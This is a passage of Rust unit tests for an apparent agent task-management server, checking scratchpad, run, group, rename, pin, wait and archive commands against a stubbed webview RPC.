                    project: Some("web".into()),
                    scope: Some("project".into()),
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        assert!(reply_proj.ok, "{reply_proj:?}");
        let Some(ReplyData::Pad(dp)) = reply_proj.data else { panic!("expected pad, got {reply_proj:?}") };
        assert_eq!(dp.task_id, "project_p1");

        // Unrecognized scope returns bad request rather than falling back to task
        let reply_bad = handle(
            &req(
                Command::PadList {
                    task: None,
                    project: None,
                    scope: Some("globall".into()),
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        assert!(!reply_bad.ok, "{reply_bad:?}");
        let err = reply_bad.error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("unknown scratchpad scope \"globall\""));
    }

    #[test]
    fn pad_read_clips_an_oversized_pad_and_says_so() {
        let host = StubHost::default();
        let big = "x".repeat(900 * 1024);
        host.script_rpc("pad", Ok(serde_json::json!({ "pads": [{ "id": "p1", "title": "" }], "content": big })));
        let reply = handle(
            &req(Command::PadRead { task: Some("solo".into()), project: None, scope: None, pad: "p1".into(), cwd: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::Pad(d)) = reply.data else { panic!("expected pad, got {reply:?}") };
        assert!(d.truncated);
        assert!(d.content.unwrap().len() < 900 * 1024);
    }

    /// `rm` and `clear` ride the same handler as the other pad verbs: the
    /// server resolves WHICH task or scope, and the webview does the deleting,
    /// because an open pad's truth is its editor. What reaches the webview is
    /// the op and the selector, and what comes back is the pads that went.
    #[test]
    fn pad_remove_and_clear_reach_the_webview_with_their_op_and_report_what_went() {
        let host = StubHost::default();
        host.script_rpc("pad", Ok(serde_json::json!({ "pads": [{ "id": "p1", "title": "findings" }] })));
        let reply = handle(
            &req(Command::PadRemove { task: Some("solo".into()), project: None, scope: None, pad: "findings".into(), cwd: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::Pad(d)) = reply.data else { panic!("expected pad, got {reply:?}") };
        assert_eq!(d.pads.iter().map(|p| p.id.as_str()).collect::<Vec<_>>(), ["p1"]);
        {
            let calls = host.rpc_calls.lock().unwrap();
            assert_eq!(calls[0].0, "pad");
            assert_eq!(calls[0].1["op"], "remove");
            assert_eq!(calls[0].1["pad"], "findings");
            assert_eq!(calls[0].1["taskId"], d.task_id);
        }

        host.script_rpc("pad", Ok(serde_json::json!({ "pads": [{ "id": "a", "title": "" }, { "id": "b", "title": "notes" }] })));
        let reply = handle(
            &req(Command::PadClear { task: None, project: None, scope: Some("global".into()), cwd: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::Pad(d)) = reply.data else { panic!("expected pad, got {reply:?}") };
        assert_eq!(d.task_id, "global");
        assert_eq!(d.pads.len(), 2);
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[1].1["op"], "clear");
        assert_eq!(calls[1].1["taskId"], "global");
        // No selector on a clear: it is everything in the target.
        assert!(calls[1].1.get("pad").is_none());
    }

    #[test]
    fn pad_errors_from_the_webview_pass_through() {
        let host = StubHost::default();
        host.script_rpc("pad", Err("no pad named \"nope\"".into()));
        let reply = handle(
            &req(Command::PadRead { task: Some("solo".into()), project: None, scope: None, pad: "nope".into(), cwd: None }, Some("tok")),
            &host,
        );
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("nope"), "{}", err.message);
    }

    #[test]
    fn run_hands_the_resolved_task_to_the_webview_and_names_it() {
        let host = StubHost::default();
        let run = |setup, stop, status, member: Option<&str>| Command::Run {
            task: Some("w3".into()), project: None, setup, stop, status,
            member: member.map(str::to_string), script: None, cwd: None,
        };
        host.script_rpc("run_script", Ok(serde_json::json!({
            "task": "", "which": "run",
            "targets": [{ "member": "", "script": "npm run dev", "tab_id": "t1", "running": true, "outcome": "started" }],
        })));
        let reply = handle(&req(run(false, false, false, None), Some("tok")), &host);
        let Some(ReplyData::Run(d)) = reply.data else { panic!("expected run, got {reply:?}") };
        assert!(d.task.contains('/'), "qualified as project/name: {}", d.task);
        assert_eq!(d.targets[0].outcome.as_deref(), Some("started"));
        let sent = host.rpc_calls.lock().unwrap().last().unwrap().1.clone();
        assert_eq!(sent, serde_json::json!({ "taskId": "w3", "which": "run", "action": "start", "member": null, "script": null }));

        host.script_rpc("run_script", Ok(serde_json::json!({ "task": "", "which": "setup", "targets": [] })));
        handle(&req(run(true, true, false, Some("api")), Some("tok")), &host);
        let sent = host.rpc_calls.lock().unwrap().last().unwrap().1.clone();
        assert_eq!(sent, serde_json::json!({ "taskId": "w3", "which": "setup", "action": "stop", "member": "api", "script": null }));

        // The webview's refusal (no script configured) is the caller's error.
        host.script_rpc("run_script", Err("no run script configured".into()));
        let err = handle(&req(run(false, false, false, None), Some("tok")), &host).error.expect("error");
        assert!(err.message.contains("no run script"), "{}", err.message);

        let before = host.rpc_calls.lock().unwrap().len();
        assert!(!handle(&req(run(false, true, true, None), Some("tok")), &host).ok);
        assert_eq!(host.rpc_calls.lock().unwrap().len(), before, "refused before the webview");

        // A named run command goes to the webview by label; it is one
        // command, so it does not combine with --setup or --member.
        let named = |setup, member: Option<&str>| Command::Run {
            task: Some("w3".into()), project: None, setup, stop: false, status: false,
            member: member.map(str::to_string), script: Some("Storybook".into()), cwd: None,
        };
        host.script_rpc("run_script", Ok(serde_json::json!({ "task": "", "which": "script", "targets": [] })));
        handle(&req(named(false, None), Some("tok")), &host);
        let sent = host.rpc_calls.lock().unwrap().last().unwrap().1.clone();
        assert_eq!(sent["script"], "Storybook");
        let before = host.rpc_calls.lock().unwrap().len();
        assert!(!handle(&req(named(true, None), Some("tok")), &host).ok, "--script with --setup");
        assert!(!handle(&req(named(false, Some("api")), Some("tok")), &host).ok, "--script with --member");
        assert_eq!(host.rpc_calls.lock().unwrap().len(), before, "refused before the webview");
    }

    fn group_cmd(task: &str, name: Option<&str>, color: Option<&str>) -> Command {
        Command::Group {
            task: Some(task.into()),
            project: None,
            name: name.map(str::to_string),
            color: color.map(str::to_string),
            cwd: None,
            caller_task: None,
            join: None,
            leave: false,
        }
    }

    /// Only a caller with no task of its own may be merged into an existing
    /// group by name. The server decides, because it is the side that knows
    /// whether the caller id names a real, live task.
    #[test]
    fn group_by_name_may_join_only_for_a_caller_outside_any_task() {
        let host = StubHost::default();
        let asks = |caller: Option<&str>| {
            let mut cmd = group_cmd("w3", Some("Review"), None);
            if let Command::Group { caller_task, .. } = &mut cmd { *caller_task = caller.map(str::to_string); }
            host.script_rpc("set_task_group", Ok(serde_json::Value::Null));
            handle(&req(cmd, Some("tok")), &host);
            let calls = host.rpc_calls.lock().unwrap();
            calls.last().unwrap().1["joinByName"].clone()
        };
        // Outside Termic: the name is the only handle it has.
        assert_eq!(asks(None), true);
        // An agent in a live task, naming its own group or another task's.
        assert_eq!(asks(Some("w3")), false);
        assert_eq!(asks(Some("w1")), false);
        // An id that is not a task here is not a caller.
        assert_eq!(asks(Some("no-such-task")), true);
    }

    #[test]
    fn group_with_no_change_only_reports_and_resolves_the_label() {
        let mut host = StubHost::default();
        // w1 leads an unnamed group w3 is in: the label is w1's live name.
        for t in host.tasks.iter_mut().filter(|t| t.id == "w1" || t.id == "w3") {
            t.group = Some(crate::TaskGroup { id: "w1".into(), name: None, color: Some("teal".into()) });
        }
        let reply = handle(&req(group_cmd("w3", None, None), Some("tok")), &host);
        let Some(ReplyData::Group(g)) = reply.data else { panic!("expected group, got {reply:?}") };
        let info = g.group.expect("w3 is grouped");
        assert_eq!(info.id, "w1");
        assert_eq!(info.name, "fix-auth");
        assert!(!info.named, "an unnamed group follows its lead");
        assert_eq!(info.color.as_deref(), Some("teal"));
        assert_eq!(info.members.first().map(String::as_str), Some("web/fix-auth"), "lead first");
        assert_eq!(info.members.len(), 2);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "a report writes nothing");
    }

    #[test]
    fn group_sends_only_the_keys_it_was_given() {
        let host = StubHost::default();
        host.script_rpc("set_task_group", Ok(serde_json::Value::Null));
        assert!(handle(&req(group_cmd("w3", Some("  Auth refactor "), None), Some("tok")), &host).ok);
        host.script_rpc("set_task_group", Ok(serde_json::Value::Null));
        // An EMPTY name is a real value ("follow the lead"), not an absent one.
        assert!(handle(&req(group_cmd("w3", Some(""), Some("pink")), Some("tok")), &host).ok);
        let calls = host.rpc_calls.lock().unwrap();
        // `joinByName` always rides along (this caller names no task of its
        // own, so it is true); name and colour only when given.
        assert_eq!(calls[0].1, serde_json::json!({ "taskId": "w3", "joinByName": true, "name": "Auth refactor" }));
        assert_eq!(calls[1].1, serde_json::json!({ "taskId": "w3", "joinByName": true, "name": "", "color": "pink" }));
    }

    fn move_cmd(task: &str, join: Option<&str>, leave: bool) -> Command {
        let mut cmd = group_cmd(task, None, None);
        if let Command::Group { join: j, leave: l, .. } = &mut cmd {
            *j = join.map(str::to_string);
            *l = leave;
        }
        cmd
    }

    #[test]
    fn group_join_moves_into_the_other_tasks_group_resolved_in_its_own_project() {
        let host = StubHost::default();
        host.script_rpc("set_task_group", Ok(serde_json::Value::Null));
        // "fix-auth" names a task in web AND in api: the moving task's own
        // project (web) settles which.
        let reply = handle(&req(move_cmd("w3", Some("fix-auth"), false), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].1, serde_json::json!({ "taskId": "w3", "join": "w1" }));
    }

    #[test]
    fn group_join_refuses_a_task_in_another_project_and_itself() {
        let host = StubHost::default();
        let other = handle(&req(move_cmd("w3", Some("api/fix-auth"), false), Some("tok")), &host);
        assert!(!other.ok);
        assert!(other.error.unwrap().message.contains("another project"));
        let own = handle(&req(move_cmd("w3", Some("w3"), false), Some("tok")), &host);
        assert!(!own.ok);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "a refused move writes nothing");
    }

    #[test]
    fn group_leave_takes_a_grouped_task_out_and_is_a_no_op_for_an_ungrouped_one() {
        let mut host = StubHost::default();
        for t in host.tasks.iter_mut().filter(|t| t.id == "w1" || t.id == "w3") {
            t.group = Some(crate::TaskGroup { id: "w1".into(), name: None, color: None });
        }
        host.script_rpc("set_task_group", Ok(serde_json::Value::Null));
        assert!(handle(&req(move_cmd("w3", None, true), Some("tok")), &host).ok);
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1, serde_json::json!({ "taskId": "w3", "leave": true }));
        // w2 is in no group: nothing to write, and that is not an error.
        assert!(handle(&req(move_cmd("w2", None, true), Some("tok")), &host).ok);
        assert_eq!(host.rpc_calls.lock().unwrap().len(), 1);
    }

    #[test]
    fn group_move_is_a_call_of_its_own() {
        let host = StubHost::default();
        let mut with_name = move_cmd("w3", Some("w1"), false);
        if let Command::Group { name, .. } = &mut with_name { *name = Some("Batch".into()); }
        assert!(!handle(&req(with_name, Some("tok")), &host).ok);
        assert!(!handle(&req(move_cmd("w3", Some("w1"), true), Some("tok")), &host).ok);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn group_refuses_an_unknown_colour_before_touching_anything() {
        let host = StubHost::default();
        let reply = handle(&req(group_cmd("w3", None, Some("mauve")), Some("tok")), &host);
        assert!(!reply.ok);
        let e = reply.error.unwrap();
        assert_eq!(e.code, ErrorCode::BadRequest);
        assert!(e.message.contains("teal"), "names the choices: {}", e.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    fn rename_cmd(task: Option<&str>, project: Option<&str>, name: &str) -> Command {
        Command::Rename {
            task: task.map(str::to_string),
            project: project.map(str::to_string),
            name: name.into(),
            cwd: None,
        }
    }

    #[test]
    fn rename_routes_through_the_webview_rpc() {
        let host = StubHost::default();
        host.script_rpc("rename_task", Ok(serde_json::Value::Null));
        let reply = handle(
            &req(rename_cmd(Some("solo"), None, "  PR 9 - retitle  "), Some("tok")),
            &host,
        );
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Rename(r)) = reply.data else { panic!("expected rename, got {reply:?}") };
        assert_eq!(r.old_name, "solo");
        assert_eq!(r.task.id, "w3");
        // The reply reflects what was PERSISTED (the post-RPC disk
        // re-read), not the pre-rename snapshot: the stub mirrors the
        // webview's write, so a stale reply fails here.
        assert_eq!(r.task.name, "PR 9 - retitle");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls.len(), 1);
        assert_eq!(calls[0].0, "rename_task");
        assert_eq!(calls[0].1["taskId"], "w3");
        // The server trims before sending; the webview must never see
        // padding it would have to re-trim.
        assert_eq!(calls[0].1["name"], "PR 9 - retitle");
    }

    #[test]
    fn pin_routes_through_the_webview_and_defaults_to_pinning() {
        let host = StubHost::default();
        host.script_rpc("pin_task", Ok(serde_json::Value::Null));
        // The wire form a remote client sends: no `pinned` means pin.
        let cmd: Command = serde_json::from_value(serde_json::json!({ "cmd": "pin", "task": "solo" })).unwrap();
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Pin(p)) = reply.data else { panic!("expected pin, got {reply:?}") };
        assert!(p.pinned);
        assert_eq!(p.task.id, "w3");
        let unpin = Command::Pin { task: Some("solo".into()), project: None, pinned: false, cwd: None };
        assert!(handle(&req(unpin, Some("tok")), &host).ok);
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls.iter().map(|c| (c.0.as_str(), c.1["taskId"].clone(), c.1["pinned"].clone())).collect::<Vec<_>>(), vec![
            ("pin_task", serde_json::json!("w3"), serde_json::json!(true)),
            ("pin_task", serde_json::json!("w3"), serde_json::json!(false)),
        ]);
    }

    #[test]
    fn pin_names_an_unknown_task_and_writes_nothing() {
        let host = StubHost::default();
        let reply = handle(&req(Command::Pin { task: Some("nope".into()), project: None, pinned: true, cwd: None }, Some("tok")), &host);
        assert!(!reply.ok);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn rename_rejects_an_empty_name_before_resolving() {
        let host = StubHost::default();
        let reply = handle(&req(rename_cmd(Some("solo"), None, "   "), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("empty"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
    }

    #[test]
    fn rename_refuses_a_same_project_duplicate() {
        // w1 "fix-auth" lives in web alongside w3 "solo"; the check is
        // case-insensitive, matching `new`'s collision rule.
        let host = StubHost::default();
        let reply = handle(&req(rename_cmd(Some("solo"), None, "Fix-Auth"), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Conflict);
        assert!(err.message.contains("web/fix-auth"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
    }

    #[test]
    fn rename_allows_a_cross_project_duplicate_and_a_case_fix() {
        // "solo" exists only in web, so api/fix-auth may take it: name
        // resolution disambiguates cross-project dups with --project.
        let host = StubHost::default();
        host.script_rpc("rename_task", Ok(serde_json::Value::Null));
        let reply =
            handle(&req(rename_cmd(Some("fix-auth"), Some("api"), "solo"), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1["taskId"], "w2");

        // Self is excluded from the duplicate check, so a case-only
        // rename of the SAME task is not a conflict with itself.
        let host = StubHost::default();
        host.script_rpc("rename_task", Ok(serde_json::Value::Null));
        let reply = handle(&req(rename_cmd(Some("solo"), None, "SOLO"), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
    }

    #[test]
    fn rename_without_a_task_resolves_from_cwd() {
        let host = StubHost::default();
        host.script_rpc("rename_task", Ok(serde_json::Value::Null));
        let cmd = Command::Rename {
            task: None,
            project: None,
            name: "retitled".into(),
            cwd: Some("/tasks/web/solo/src".into()),
        };
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1["taskId"], "w3");
    }

    #[test]
    fn rename_ambiguous_name_errors_without_touching_the_webview() {
        let host = StubHost::default();
        let reply = handle(&req(rename_cmd(Some("fix-auth"), None, "new"), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Ambiguous);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn an_exact_id_match_beats_a_task_named_like_that_id() {
        // A task renamed (or created) with another task's ID as its NAME
        // must not shadow id lookups into ambiguity: ids are the handle
        // the injected help tells agents to hold. w1 is a task id in the
        // default fixture; name w3 "w1" and resolve "w1" by id.
        let mut host = StubHost::default();
        host.tasks[2].name = "w1".into(); // w3's record, now NAMED "w1"
        let (projects, tasks) = host.projects_tasks();
        let t = resolve_by_name(&projects, &tasks, "w1", None).expect("id resolves");
        assert_eq!(t.id, "w1", "the id's task wins, not the impostor name");
        // The impostor is still reachable by ITS id.
        let t = resolve_by_name(&projects, &tasks, "w3", None).expect("impostor by id");
        assert_eq!(t.name, "w1");
    }

    #[test]
    fn rename_rpc_failure_is_internal() {
        let host = StubHost::default();
        host.script_rpc("rename_task", Err("webview exploded".into()));
        let reply = handle(&req(rename_cmd(Some("solo"), None, "new"), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("rename failed"), "{}", err.message);
    }

    #[test]
    fn new_wait_without_delivery_report_is_not_delivered() {
        // A webview reload during the settle window drops the injection
        // silently; the PTY survives idle. Exit 0 must not happen.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        host.push_states(&[(
            "nw1",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, wait, .. } = &mut cmd {
            *prompt = Some("fix it".into());
            *wait = true;
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
        let wait = n.wait.expect("wait result");
        assert_eq!(wait.outcome, WaitOutcome::NotDelivered);
        assert!(wait.detail.is_some(), "carries the reason");
    }

    // ── wait ─────────────────────────────────────────────────────────

    fn wait_cmd(task: &str, timeout_ms: Option<u64>) -> Command {
        Command::Wait { task: Some(task.into()), project: None, timeout_ms, tab: None, cwd: None }
    }

    #[test]
    fn wait_returns_immediately_when_quiescent() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.task_id, "w3");
        assert_eq!(w.result.outcome, WaitOutcome::Done);
        // An agent parked on a question maps to needs-input (exit 3).
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "waiting".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!() };
        assert_eq!(w.result.outcome, WaitOutcome::NeedsInput);
    }

    #[test]
    fn wait_refuses_inactive_and_incapable_targets() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "inactive".into(), tabs: 0, queued: 0, capable: false, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let err = handle(&req(wait_cmd("solo", None), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("no agent is open"), "{}", err.message);
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: false, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let err = handle(&req(wait_cmd("solo", None), Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("work-done"), "{}", err.message);
    }

    #[test]
    fn wait_quiescence_requires_an_empty_queue() {
        // Settle alone races send's queueing (docs/plans/cli.md): a
        // "done" agent with a queued message is NOT quiescent.
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 1, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(wait_cmd("solo", Some(120)), Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.result.outcome, WaitOutcome::Timeout);
    }

    #[test]
    fn wait_times_out_while_working() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let started = Instant::now();
        let reply = handle(&req(wait_cmd("solo", Some(100)), Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.result.outcome, WaitOutcome::Timeout);
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn wait_unblocks_on_a_push() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&req(wait_cmd("solo", None), Some("tok")), &host));
            std::thread::sleep(Duration::from_millis(60));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
            assert_eq!(w.result.outcome, WaitOutcome::Done);
            assert_eq!(w.result.state.as_deref(), Some("done"));
        });
    }

    #[test]
    fn wait_fails_when_the_cache_goes_stale_mid_wait() {
        // The webview stopped reporting (reload that never came back):
        // a frozen "working" snapshot must fail the wait, not hold it
        // forever. CACHE_STALE_AFTER is test-shrunk to 800ms.
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let started = Instant::now();
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("stopped reporting"), "{}", err.message);
        assert!(started.elapsed() >= Duration::from_millis(700), "not before the cutoff");
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn wait_answers_from_a_stale_cache_when_already_quiescent() {
        // Staleness only matters when we would KEEP waiting: an idle
        // occluded webview is not a dead one, so a quiescent cached
        // state is returned even past the cutoff.
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        std::thread::sleep(Duration::from_millis(900)); // age past the 800ms test cutoff
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.result.outcome, WaitOutcome::Done);
    }

    #[test]
    fn wait_reports_a_task_the_ui_does_not_know() {
        // Cache populated, but no entry for this task (fresh create the
        // store has not loaded, or it vanished): after the grace the
        // error names the task, not a dead UI.
        let host = StubHost::default();
        host.push_states(&[(
            "w1",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("this task"), "{}", err.message);
    }

    #[test]
    fn ready_latch_blocks_until_set() {
        let latch = ReadyLatch::new();
        assert!(!latch.wait(Duration::from_millis(30)), "unset latch times out");
        latch.set();
        assert!(latch.wait(Duration::from_millis(1)), "set latch returns immediately");
        // Cross-thread: a waiter wakes on set().
        let latch = std::sync::Arc::new(ReadyLatch::new());
        let l2 = latch.clone();
        let t = std::thread::spawn(move || l2.wait(Duration::from_secs(5)));
        std::thread::sleep(Duration::from_millis(20));
        latch.set();
        assert!(t.join().unwrap());
    }

    #[test]
    fn new_rejects_a_disabled_agent() {
        let mut host = StubHost::default();
        host.agents.push(AgentMeta {
            id: "parked".into(),
            kind: "agent".into(),
            work_done: true,
            disabled: true,
            id_resume: false,
            accounts: Vec::new(),
            account_labels: Default::default(),
        });
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent, .. } = &mut cmd {
            *agent = Some("parked".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("disabled"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
    }

    #[test]
    fn new_account_is_matched_against_the_agent_and_sent_as_spelled_in_settings() {
        let mut host = StubHost::default();
        host.agents.push(AgentMeta {
            id: "acct".into(),
            kind: "agent".into(),
            work_done: true,
            disabled: false,
            id_resume: false,
            accounts: vec!["Work".into(), "Client A".into()],
            account_labels: [("Client A".to_string(), "Acme seat".to_string())].into(),
        });
        // Unknown: refused before the webview, with the known names.
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent, account, .. } = &mut cmd {
            *agent = Some("acct".into());
            *account = Some("Nope".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("Work, Client A"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty(), "nothing reached the webview");
        // Known, typed in another case: the Settings spelling goes out.
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent, account, .. } = &mut cmd {
            *agent = Some("acct".into());
            *account = Some("client a".into());
        }
        assert!(handle(&req(cmd, Some("tok")), &host).ok);
        assert_eq!(rpc_params(&host, "new_task")["account"], "Client A");
        // By its label: the NAME goes out, because the name is the store.
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw2" })));
        let mut cmd = new_cmd("shiny-2", Some("web"));
        if let Command::New { agent, account, .. } = &mut cmd {
            *agent = Some("acct".into());
            *account = Some("acme SEAT".into());
        }
        let r = handle(&req(cmd, Some("tok")), &host);
        assert!(r.ok, "{:?}", r.error);
        let sent: Vec<_> = host.rpc_calls.lock().unwrap().iter()
            .filter(|(m, _)| m == "new_task").map(|(_, p)| p["account"].clone()).collect();
        assert_eq!(sent.last().unwrap(), "Client A");
    }

    #[test]
    fn new_treats_a_blank_prompt_as_no_prompt() {
        // A whitespace prompt must not mint a prompt id nothing ever
        // reports on (it would burn the delivery timeout under --wait).
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, .. } = &mut cmd {
            *prompt = Some("   ".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert!(calls[0].1["prompt"].is_null());
        assert!(calls[0].1["promptId"].is_null());
    }

    #[test]
    fn wait_errors_when_the_ui_never_pushed() {
        let host = StubHost::default();
        let reply = handle(&req(wait_cmd("solo", None), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Internal);
        assert!(err.message.contains("not reported"), "{}", err.message);
    }

    #[test]
    fn watch_aborts_when_the_client_hangs_up() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let mut sink = VecSink { fail: true, ..Default::default() };
        let started = Instant::now();
        let reply =
            handle_request(&req(wait_cmd("solo", None), Some("tok")), &host, &mut sink);
        // The watch must END (not spin forever) once the heartbeat
        // write fails; the reply itself would also fail to send.
        assert!(started.elapsed() < Duration::from_secs(5));
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.result.detail.as_deref(), Some("client disconnected"));
    }

    // ── archive ──────────────────────────────────────────────────────

    #[test]
    fn archive_kills_ptys_before_the_webview_archive() {
        let host = StubHost::default();
        host.script_rpc("archive_task", Ok(serde_json::Value::Null));
        let reply = handle(
            &req(Command::Archive { task: "solo".into(), project: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::Archive(a)) = reply.data else { panic!("expected archive, got {reply:?}") };
        assert_eq!(a.task_id, "w3");
        assert_eq!(a.project, "web");
        assert_eq!(a.killed_agents, 1);
        // Order is the point: attach sessions get their in-band reason,
        // then SIGKILL strictly before the archive RPC (removing a
        // worktree under a live agent is undefined).
        assert_eq!(
            *host.ops.lock().unwrap(),
            vec!["detach:w3:archived", "kill:w3", "rpc:archive_task"]
        );
    }

    #[test]
    fn archive_unknown_task_errors_without_side_effects() {
        let host = StubHost::default();
        let reply = handle(
